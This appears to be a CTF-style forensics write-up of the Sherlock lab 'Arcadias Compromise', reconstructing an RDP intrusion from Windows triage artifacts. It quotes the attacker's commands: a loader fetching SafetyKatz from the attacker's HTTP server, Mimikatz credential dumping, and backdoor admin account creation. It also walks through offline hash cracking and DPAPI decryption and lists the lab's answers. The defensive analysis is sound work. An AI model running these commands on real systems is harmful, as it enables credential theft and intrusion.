---
title: "Arcadias Compromise"
date: "2026-10-16T13:27:34.000Z"
cover: "./featured.png"
platform: "hackthebox"
kind: "sherlock"
---
## TL;DR

> [!todo]+TL;DR  
>A threat actor called `SH4D0W` brute forced their way into a workstation's RDP session within the entreprise's network then proceeded to allow a custom rule for a non-standard RDP port.   
>After some failed logins, they succeeded to upload `Mimikatz` on the compromised host which was used later to dump secrets, exfiltrate important credentials and successfully pivoted to another workstation via a stolen RDP session.   


## Handout

The given files are a **triage collection** made with [KAPE](https://www.kroll.com/en/services/cyber/reactive-services/kroll-artifact-parser-and-extractor-kape). The latter is a free tool that copies only the interesting files off a Windows machine.

How do we *know* it was KAPE? The folder literally contains KAPE's own receipts:

- `2026-01-10T16_11_07_6591185_CopyLog.csv`: Contains a list of every file KAPE copied.
- `...SkipLog.csv`: Contains the skipped files.

And the folder is laid out exactly like a Windows `C:\` drive (`C/Windows/...`,
`C/Users/...`). So instead of browsing a live PC, we open these copied files with offline
parsers.

### 1.2 The free tools you'd install first

Everything here is offline and free. These are the **industry-standard, public** tools a
real analyst reaches for:

| Job | Tool (all free) | Where to get it |
|---|---|---|
| Parse Event Logs (`.evtx`) | **EvtxECmd** (Eric Zimmerman) → view CSV in **Timeline Explorer** | ericzimmerman.github.io |
| Fast evtx threat-hunting | **Chainsaw** or **Hayabusa** (Sigma-rule scanners) | github.com/WithSecureLabs/chainsaw |
| Parse the Registry | **Registry Explorer / RECmd** (Zimmerman), or **RegRipper** | ericzimmerman.github.io |
| Parse Prefetch (`.pf`) | **PECmd** (Zimmerman), or **WinPrefetchView** (NirSoft) | ericzimmerman.github.io |
| Parse SRUM database | **SrumECmd** (Zimmerman), or **SRUM-Dump** (Mark Baggett) | ericzimmerman.github.io |
| Parse Amcache / MFT | **AmcacheParser**, **MFTECmd** (Zimmerman) | ericzimmerman.github.io |
| Dump password hashes offline | **impacket `secretsdump.py`**, or **mimikatz** `lsadump::sam` | github.com/fortra/impacket |
| Crack an NTLM hash | **hashcat** (`-m 1000`) + `rockyou.txt` | hashcat.net |
| Decrypt DPAPI secrets | **impacket `dpapi.py`**, or **mimikatz** `dpapi::`, or **DPAPIlab** | github.com/fortra/impacket |
| Rebuild RDP bitmap cache | **BMC-Tools** (ANSSI) + **RdpCacheStitcher** | github.com/ANSSI-FR/bmc-tools |

> [!tip]+Tools used in this writeup
>Instead of many GUIs and clickable interfaces, I used the cli-equivalent tools to 

### 1.3 Golden rule

**Never modify the evidence.** We only ever *read* these files. We never mount them
writable and we never execute the attacker's `Loader.exe`.

---

## 2. Always build a timeline first

Before chasing any single question, convert the Event Logs to something searchable. In the
real world: run **EvtxECmd** across the whole `logs` folder and load the CSV into
**Timeline Explorer**; or point **Chainsaw**/**Hayabusa** at the folder for an
instant "here's the suspicious stuff" report.

The Event Logs live where Windows *always* keeps them:

```
C/Windows/System32/winevt/logs/*.evtx
```

> **A gotcha that trips up beginners:** some of these logs looked almost empty at first. On
> Windows, the *header* of an `.evtx` file says how many records it has — but when a log is
> cleared (or partially damaged) that header lies. The real records are stored in 64 KB
> "chunks" inside the file, each starting with the signature `ElfChnk`. Good tools
> (EvtxECmd, Chainsaw) **carve those chunks directly** and recover records the header tried
> to hide. Doing that here turned "~150 Security records" into **281**, and recovered
> **1,424** RDP records. Lesson: *an empty-looking log is not an empty log.*

The very first thing the recovered Security log tells us:

```
2026-01-10 15:36:03   Event ID 1102 — "The audit log was cleared"
```

**Event ID 1102 = someone wiped the Security log.** That's a classic anti-forensics move,
and it hands us our anchor time: the incident centers on **2026-01-10, ~15:36 UTC onward**.

---

## 3. Task 1 — Which port is RDP listening on?

**Asked:** The admin changed RDP's default port. What port is it on now?

**Where does this live, and why?** A listening port is not something that gets written to a
log every day — it's a **configuration setting**. On Windows, configuration lives in the
**Registry**. RDP (the "Terminal Server" service) reads its port from one specific key:

```
HKLM\SYSTEM\ControlSet001\Control\Terminal Server\WinStations\RDP-Tcp   →   PortNumber
```

The Registry is stored on disk as "hive" files. The one we need is `SYSTEM`:

```
C/Windows/System32/config/SYSTEM
```

**How to open it:** load that `SYSTEM` file in **Registry Explorer**, navigate to the key
above, and read `PortNumber`. (RegRipper's `rdp` plugin prints it automatically.)

> **Why `ControlSet001` and not `CurrentControlSet`?** On a live PC you'd see
> `CurrentControlSet`, but that's a runtime alias that doesn't exist in an offline hive.
> Offline, Windows keeps numbered copies (`ControlSet001`, `002`...). The value
> `HKLM\SYSTEM\Select\Current` tells you which one was live — here it's `1`, so we read
> `ControlSet001`.

**Found:**

```
PortNumber = 17290     (0x438A in hex)
```

Default RDP is 3389, so it's definitely been moved. **Answer: `17290`**

---

## 4. Task 2 — Which firewall rule exposed RDP?

**Asked:** Name the Windows Firewall rule that allowed external access to RDP.

**Why look here?** Changing the port does nothing unless the firewall also *allows* traffic
to port 17290 from outside. Firewall rules are **also in the `SYSTEM` hive**:

```
HKLM\SYSTEM\ControlSet001\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules
```

Each value under that key is one firewall rule, written as a `|`-separated string. We scan
for any rule that **Allows**, is **Inbound** (`Dir=In`), and uses **LPort=17290**:

```
{53710C27-1EE9-4493-957C-DAEEC38707DE} =
   v2.30|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=17290|Name=RDP_Rock$|
```

The normal built-in RDP rules still point at 3389; this hand-made extra rule is the one
that actually let the attacker reach the moved service. Its `Name=` field is the answer.

**How to open it:** Registry Explorer on `SYSTEM` → that `FirewallRules` key; or RegRipper's
`firewall` plugin, then search the output for `17290`.

**Answer: `RDP_Rock$`**

> **Spot the breadcrumb:** "**Rock**" is a nudge toward **rockyou.txt**, the password list
> we'll use in Task 12. Lab authors love planting hints in names.

---

## 5. Tasks 3–5 — Who attacked, from where, and how many tries?

**Asked:** the attacker's external IP, the name of their workstation, and how many failed
RDP logons happened before they got in.

**Why the Security log?** Logons — successful and failed — are the Security log's whole
reason for existing. The Event IDs every analyst memorizes:

| Event ID | Meaning |
|---|---|
| **4625** | Failed logon |
| **4624** | Successful logon |
| 4634 / 4647 | Logoff |
| 4672 | Admin privileges granted at logon |

**How to find them:** in Timeline Explorer, filter the EvtxECmd output to `Security.evtx`
and `EventId = 4625`. (Or `chainsaw hunt` will flag the brute force for you automatically.)

Grouping the failures, they're almost copy-paste identical:

```
87 × Event ID 4625, all with:
   TargetUserName  = SchematicsAdmin      (the account being guessed)
   IpAddress       = 34.175.199.240       (where the guesses come from)
   WorkstationName = SH4D0W               (the attacker's machine name)
   LogonType       = 3 (network)
   SubStatus       = 0xC000006A           ("user exists, wrong password")
   Time span       : 15:36:48 → 15:54:08  (one try every ~12 seconds, like clockwork)
```

A metronome-steady stream of wrong passwords against one account from one outside IP is the
textbook signature of a **brute-force attack**. The `0xC000006A` sub-status is a nice
detail: it means the *username was valid* but the *password was wrong* — so the attacker
already knew `SchematicsAdmin` existed and was just hammering the password.

- **Task 3 — Attacker IP: `34.175.199.240`**
- **Task 4 — Workstation: `SH4D0W`** (the name the attacking RDP client announced)
- **Task 5 — Failed attempts: `87`**

> **Always cross-check a number.** The dedicated RDP log
> `Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx` recorded
> **89** inbound connection events (Event ID 261) and exactly **one** "authentication
> succeeded" (Event ID 1149). 87 failures + the 2 connections tied to the successful login
> ≈ 89. Two independent logs agree, so we trust `87`.

---

## 6. Task 6 — When did the attacker finally get in?

**Asked:** The timestamp of the successful RDP authentication.

**Where:** two logs confirm the same moment —

1. **Security.evtx — Event ID 4624** (successful logon): first success for
   `SchematicsAdmin` from `34.175.199.240` at **15:54:20–15:54:21**.
2. **RemoteConnectionManager — Event ID 1149** ("User authentication succeeded"): same user,
   same IP, at **15:54:21**.

The last failed guess was at 15:54:08; about 13 seconds later the right password landed.

**Answer: `2026-01-10 15:54:21`**

> **Junior note on sub-second messiness:** you'll actually see a 4624 at 15:54:20 that
> immediately disconnects — that's just RDP's encryption handshake retrying, not a real
> session. The session that *sticks* authenticates at 15:54:21, which also matches the RDP
> "auth succeeded" event. When two logs point at the same second, that's your answer. (If a
> checker is picky, `15:54:20` is the only alternative.)

---

## 7. Tasks 7–8 — The malware they dropped, and when it ran

**Asked:** the full path of the file the attacker dropped and ran, and the first time it
executed.

### Evidence A — PowerShell command history (the attacker's confession)

This is the single most valuable file in this whole case, and it's **plain text**. Windows
quietly saves *every command typed into PowerShell*, per user, forever:

```
C/Users/schem/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadline/ConsoleHost_history.txt
```

**How to open it:** just open it in Notepad / `cat`. No tool needed. Here it reads like a
play-by-play:

```powershell
cd $env:temp          # move into C:\Users\schem\AppData\Local\Temp
explorer .
ls
clear
cmd /c .\Loader.exe -path http://34.175.199.240:7777/SafetyKatz.exe privilege::debug sekurlsa::logonpasswords exit
cmd /c .\Loader.exe -path http://34.175.199.240:7777/SafetyKatz.exe vault::cred exit
cmd /c .\Loader.exe -path http://34.175.199.240:7777/SafetyKatz.exe "vault::cred /patch" exit
cmd /c net user IT_Support StrongPwd_IT2025!!! /add
cmd /c net localgroup Administrators IT_Support /add
exit
.\kape.exe --tsource C: ...        # <- this is the RESPONDER, not the attacker
```

So the dropped binary is `Loader.exe`, run from the user's Temp folder.

### Evidence B — Prefetch (independent proof it really ran)

The history shows what was *typed*. **Prefetch** proves what actually *executed*. Windows
creates a small `.pf` file the first time a program runs, to speed up future launches — and
it records the program's name, how many times it ran, when it last ran, and files it
touched. These live in:

```
C/Windows/prefetch/LOADER.EXE-43099C31.pf
```

**How to open it:** run **PECmd.exe** against the prefetch folder (or open the `.pf` in
NirSoft **WinPrefetchView**). You get:

```
Executable : LOADER.EXE
Run count  : 3
Last runs  : 2026-01-10 15:59:36, 16:00:13, 16:00:48
Referenced : \VOLUME{...}\USERS\SCHEM\APPDATA\LOCAL\TEMP\LOADER.EXE
```

Prefetch gives us two things the text history can't: the **full absolute path** and the
**exact first-run time** (the earliest of the three "last run" slots). Three runs = the
three `Loader.exe` commands in the history. Everything lines up.

- **Task 7 — Path: `C:\Users\schem\AppData\Local\Temp\Loader.exe`**
- **Task 8 — First run: `2026-01-10 15:59:36`**

> **What is `Loader.exe`?** Look at its arguments: it fetches `SafetyKatz.exe` (a well-known
> **Mimikatz** packaging) from the attacker's web server and runs Mimikatz commands like
> `sekurlsa::logonpasswords` and `vault::cred`. So `Loader.exe` is a **Mimikatz loader** —
> a tiny downloader that runs the real credential-stealer in memory. That "in memory" part
> matters for the next tasks.

---

## 8. Task 9 — The exact credential-dumping command

**Asked:** The full command used to dump stored credentials *while evading in-memory
protections*.

Straight from the PowerShell history, there are three dumping commands. The wording
("evading in-memory protections") points to a specific one. Compare them:

- `sekurlsa::logonpasswords` — reads passwords out of **LSASS** memory. Noisy.
- `vault::cred` — reads Windows **Credential Manager** (saved passwords).
- `vault::cred /patch` — the **`/patch`** switch *modifies the credential service in
  memory* so it hands back secrets it would normally protect. **That in-memory patching is
  the "evasion" the question describes.**

It also matches the question's answer template exactly
(`*** /* .\******.*** ...  "*****::**** /*****" ****`).

**Answer:**
```
cmd /c .\Loader.exe -path http://34.175.199.240:7777/SafetyKatz.exe "vault::cred /patch" exit
```

---

## 9. Tasks 10–11 — How much data it pulled, and the MITRE ID

**Asked:** how many kilobytes of network were used receiving that remote dump tool, and the
MITRE ATT&CK sub-technique.

### Why SRUM?

`Loader.exe` downloads `SafetyKatz.exe` **over HTTP** from the attacker's server, so there's
a network footprint — but event logs don't record per-app bandwidth. Windows keeps that in
**SRUM** (System Resource Usage Monitor), the database behind Settings → Network → "Data
usage." It lives at:

```
C/Windows/System32/SRU/SRUDB.dat     (an ESE database — same engine as old Exchange/JET)
```

**How to open it:** run **SrumECmd** (Zimmerman) — it produces a `NetworkUsage` CSV — or use
Mark Baggett's **SRUM-Dump** (makes an Excel workbook). Open it in Timeline Explorer / Excel
and filter the Network Usage table for `loader.exe`:

```
App  = \users\schem\appdata\local\temp\loader.exe
Time = 2026-01-10 15:59
BytesReceived = 3,946,848      BytesSent = 91,783
```

Convert to kilobytes: 3,946,848 ÷ 1000 = **3946.848 KB**, which matches the mask `****.***`.

**Task 10 — `3946.848`**

> **Honesty note for juniors:** SRUM groups usage into ~hourly buckets per app, so this is
> the Loader.exe network use *for that window* (the SafetyKatz downloads), not provably one
> single command. But it's the only artifact and value that fits the question and the mask.
> (If a grader expects KiB, 3,946,848 ÷ 1024 = `3854.344` is the alternative.)

### MITRE mapping

The command reads the **Windows Credential Manager / Vault**. In the MITRE ATT&CK framework
(the standard catalog of attacker techniques) that's:

- Technique **T1555 – Credentials from Password Stores**
- Sub-technique **T1555.004 – Windows Credential Manager**

Matches the mask `*****.***`.

**Task 11 — `T1555.004`**

---

## 10. Task 12 — Crack the compromised user's password

**Asked:** The password of the compromised account, `SchematicsAdmin`.

Windows never stores your password as plain text — it stores a one-way **NTLM hash**. So the
plan is: **(1) extract the hash from the evidence, (2) crack the hash.**

### Step 1 — Get the hash out of the Registry

Local account hashes are in the **SAM** hive, locked with a key that's split across the
**SYSTEM** hive. Both were collected:

```
C/Windows/System32/config/SAM
C/Windows/System32/config/SYSTEM
C/Windows/System32/config/SECURITY   (also handy — has LSA secrets & cached creds)
```

**How to open it:** the standard offline command is impacket's **secretsdump.py** in `LOCAL`
mode (it just reads the three files — nothing on any live machine):

```
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL
```

*(Alternatively, load the SAM+SYSTEM hives into **mimikatz** with `lsadump::sam`.)*

Output (trimmed to the interesting lines):

```
SchematicsAdmin:1001:aad3b435...:e41c0696167f2253dd914ad18f60f4c5:::
IT_Support:1005:aad3b435...:0403a380239b37a101dac9980400c444:::   <- the backdoor from Task 14
```

The part after the second colon-group is the **NTLM hash**:
`e41c0696167f2253dd914ad18f60f4c5`.

### Step 2 — Crack it with hashcat + rockyou

Remember the `RDP_Rock$` firewall rule? That's the hint to use **rockyou.txt**, the famous
leaked password list that ships with Kali and SecLists. The standard command:

```
hashcat -m 1000 e41c0696167f2253dd914ad18f60f4c5 rockyou.txt
```

- `-m 1000` tells hashcat the hash type is **NTLM**.
- hashcat tries every word in rockyou, hashes it, and stops when a hash matches.

It cracks almost instantly:

```
e41c0696167f2253dd914ad18f60f4c5  :  arcadesarefun1
```

**Answer: `arcadesarefun1`**

> **How we verified it (and why you should too):** always confirm a cracked password is
> real before reporting it. An NTLM hash is just `MD4(password encoded as UTF-16LE)`. You
> can prove the match in one line of Python:
> ```python
> from Crypto.Hash import MD4
> MD4.new('arcadesarefun1'.encode('utf-16-le')).hexdigest()
> # -> e41c0696167f2253dd914ad18f60f4c5  ✓ matches
> ```
> If the computed hash equals the one from SAM, the password is correct. (On the locked-down
> box used here, hashcat wasn't available, so we scripted this MD4 check across rockyou and
> cross-checked it with a second MD4 library — same result. With a normal kit, the hashcat
> line above is all you need.)

---

## 11. Task 13 — Recover the stolen privileged credentials (DPAPI)

**Asked:** List the credentials the attacker stole from a privileged account.

The attacker's own Notepad note (Task 17) says **"RDP Dpapi Investigation!"** — a giant
arrow pointing at **DPAPI**. Let's follow it.

### What is DPAPI, in plain terms?

When Windows saves a password for you (like a saved RDP login in "Remote Desktop
Connection"), it encrypts it with the **Data Protection API (DPAPI)**. The chain of keys is:

```
the user's Windows password
        │ unlocks
        ▼
a per-user "master key" file
        │ decrypts
        ▼
the saved-credential file  ──►  the plain-text saved password
```

Because we already cracked `schem`'s password in Task 12, we hold the top of that chain and
can unwind the whole thing — **offline**.

### Step 1 — Find the pieces

```
Master keys:
   C/Users/schem/AppData/Roaming/Microsoft/Protect/S-1-5-21-...-1001/
      Preferred                              <- tiny file naming the ACTIVE master key
      20ff648d-6f0e-4e7d-8e21-e03f60c70bcc   <- the master key the "Preferred" file points to

Saved credentials:
   C/Users/schem/AppData/Local/Microsoft/Credentials/
      DFBE70A7...   (11 KB)
      CE1A2553...   (512 B)
```

The `Preferred` file just encodes the GUID (the long hex name) of the master key currently
in use — decode it and it points at the `20ff648d-...` file.

> We also need `schem`'s **SID** (the account's unique ID,
> `S-1-5-21-1647212120-100202105-1951300903-1001`) because DPAPI mixes it into the key math.
> We have it from literally every Security event for that user.

### Step 2 — Decrypt the master key using the password

**How to open it:** impacket's **dpapi.py** (or mimikatz `dpapi::masterkey`):

```
dpapi.py masterkey -file .../Protect/S-1-5-21-...-1001/20ff648d-6f0e-4e7d-8e21-e03f60c70bcc \
    -sid S-1-5-21-1647212120-100202105-1951300903-1001 \
    -password 'arcadesarefun1'
```

→ it prints `Decrypted key: 0x05e0411294282ec8...530293`. That's the unlocked master key.

> **If you didn't have the password:** you could instead extract the master key's own hash
> with **DPAPImk2john** and crack *that* with John/hashcat. Here we already had the password,
> so the direct route works.

### Step 3 — Use the master key to decrypt the saved credentials

```
dpapi.py credential -file .../Credentials/CE1A2553... -key 0x05e04112...530293
```

→

```
[CREDENTIAL]
Type     : CRED_TYPE_DOMAIN_PASSWORD
Target   : Domain:target=TERMSRV/ARCADIA-WS02      <- a saved RDP login for the 2nd machine!
Username : LogisticsManager
Password : Wohooo_TrY_4nD_Gu3Ss_1T!
```

A saved RDP credential for **ARCADIA-WS02**, under the privileged account
**LogisticsManager**. Note it came out as *plain text with no cracking* — Credential Manager
is designed to give passwords back to the user, so once DPAPI is unlocked, the password is
simply there.

**Answer: `LogisticsManager:Wohooo_TrY_4nD_Gu3Ss_1T!`**

> **Corroboration:** Security Event **4648** ("logon using explicit credentials") at
> 16:04:36/16:04:42 shows `SchematicsAdmin` using `LogisticsManager` to reach ARCADIA-WS02.
> And the credential file's "last written" time (14:25) is *before* the attack — so this was
> a legitimate password the victim had saved, which the attacker **stole and reused** to
> move to the next machine. That's textbook credential theft → lateral movement.

---

## 12. Task 14 — When was the backdoor account created?

**Asked:** When did the attacker set up their persistence account?

The last two attacker commands in the PowerShell history were:

```powershell
cmd /c net user IT_Support StrongPwd_IT2025!!! /add       # create a new local account
cmd /c net localgroup Administrators IT_Support /add       # make it a local admin
```

They made a local account named **`IT_Support`** (chosen to blend in with real IT accounts)
and gave it admin rights — so they can get back in even if `SchematicsAdmin`'s password gets
reset. This is **persistence**.

**Where's the authoritative timestamp?** The Security log audits account management. Filter
EvtxECmd output for these IDs:

| Event ID | Meaning | Time |
|---|---|---|
| **4720** | A user account was created (`IT_Support`) | **16:03:27** |
| 4722 | Account enabled | 16:03:27 |
| 4732 | Member added to a local group (Administrators) | 16:03:39 |

We also saw `IT_Support` (RID 1005) in the `secretsdump` output earlier, confirming the
account is really in SAM.

**Answer: `2026-01-10 16:03:27`** (Event 4720, the creation moment).

---

## 13. Tasks 15–16 — Jumping to the second machine

**Asked:** When did this machine connect onward and start a session, and what's the second
machine's hostname?

**Key idea for beginners — direction matters.** Earlier we read the logs of RDP coming *in*
to SCHEMATICS. Now SCHEMATICS is making an RDP connection *out*, so we read the **client**
log (a different file):

```
C/Windows/System32/winevt/logs/Microsoft-Windows-TerminalServices-RDPClient%4Operational.evtx
```

Important client-side Event IDs:

| Event ID | Meaning |
|---|---|
| 1024 | Client is trying to connect to a named server |
| 1102 | The server's resolved address |
| **1027** | Connected — the session actually begins |

The trail:

```
16:04:35   1024   Server Name   = ARCADIA-WS02
16:04:43   1102   ServerAddress = fe80::...   (a link-local IPv6 — i.e. same local network)
16:04:50   1027   DomainName    = ARCADIA-WS02, SessionId = 2   <- session established
```

This matches the moment the stolen `LogisticsManager` credential was used (the 4648 events).

- **Task 15 — Session started: `2026-01-10 16:04:50`** (Event 1027)
- **Task 16 — Second host: `ARCADIA-WS02`**

The `fe80::` address tells us the second box is **inside the same network** — the attacker
went: internet brute-force → foothold on SCHEMATICS → internal hop to ARCADIA-WS02.

---

## 14. Task 17 — What did they type in Notepad on the second machine?

**Asked:** The contents of a Notepad window on the second system.

This is the coolest artifact in the box, because the answer only survives **as an image**.

### Why an RDP bitmap cache exists

When you RDP to a machine, to save bandwidth your client caches little squares (tiles) of
the remote screen, so unchanged parts don't get re-sent. Those tiles are stored on the
**client** (SCHEMATICS) here:

```
C/Users/schem/AppData/Local/Microsoft/Terminal Server Client/Cache/
   Cache0000.bin    (the persistent cache; starts with the text "RDP8bmp")
   bcache24.bmc
```

Because `schem` RDP'd from SCHEMATICS *to* ARCADIA-WS02, pieces of **WS02's screen** are
sitting in this cache. We can rebuild them into a picture.

### How to rebuild it (standard tools)

The go-to public tools are **BMC-Tools** (by ANSSI, the French cyber agency) to carve the
individual tiles out, then **RdpCacheStitcher** to drag them into a readable montage:

```
bmc-tools.py -s Cache0000.bin -d ./tiles      # extract every 64x64 tile as a PNG
# then load ./tiles into RdpCacheStitcher and arrange the text tiles
```

> **Why it looks like a jigsaw:** tiles are saved in the order they were cached, *not* in
> screen order, and identical tiles are stored only once. So you get a wall of little
> squares and you reassemble the interesting ones (the text) by eye. That's exactly what
> RdpCacheStitcher is for.

Reassembled, the tiles clearly show an **`*Untitled - Notepad`** window on ARCADIA-WS02 with
big text:

```
RDP Dpapi Investigation!
```

The gaps between words show up as underscores (`_`) in the tiles that captured the bottom of
the line, so the intended string is:

**Answer: `RDP_Dpapi_Investigation!`**

> Two honest caveats: Notepad's status bar read "Col 27" while only ~24 glyphs are visible
> (maybe trailing spaces), and if a checker wants the literal rendered text,
> `RDP Dpapi Investigation!` (with spaces) is the fallback. Either way — this note is also
> the hint that sent us to DPAPI back in Task 13.

---

## 15. Task 18 — How long was the attacker's session?

**Asked:** How many seconds was the attacker's RDP session on the first host active?

A duration is just `end − start`. The subtlety for beginners: **different logs mark the
start/end a few seconds apart**, so pick a consistent, session-scoped pair and corroborate.

The cleanest sources are the **LocalSessionManager** log (session connect/disconnect) and the
**RdpCoreTS** log (the raw connection):

```
LocalSessionManager:
   15:54:25   Event 25 (reconnect, session active)   →   16:05:37   Event 24 (disconnect)
RdpCoreTS:
   15:54:21   (auth succeeded)                       →   16:05:34   Event 102 (disconnected)
```

Both pairs work out to ~672 seconds:

| Start | End | Seconds |
|---|---|---|
| 15:54:25.93 (session active) | 16:05:37.85 (disconnect) | 671.9 → **672** |
| 15:54:21.92 (auth ok) | 16:05:34.29 (disconnect) | 672.4 → **672** |

(Measuring the raw logon→logoff in the Security log gives 672.9 ≈ 673, one second off —
which is why we prefer the session-scoped events.)

**Answer: `672`** (if rejected, try `673`, then `674`.)